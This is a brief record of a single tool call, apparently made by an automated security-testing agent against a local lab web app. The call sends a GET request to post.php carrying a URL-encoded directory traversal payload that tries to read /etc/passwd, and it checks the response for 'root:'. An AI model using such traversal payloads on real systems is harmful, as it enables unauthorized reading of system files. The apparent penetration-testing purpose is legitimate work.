# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_identifier":"post_php_case_mixed_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"id=..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"next_movements":[{"id":"post_php_remaining_bypass","op":"done"}]}
```

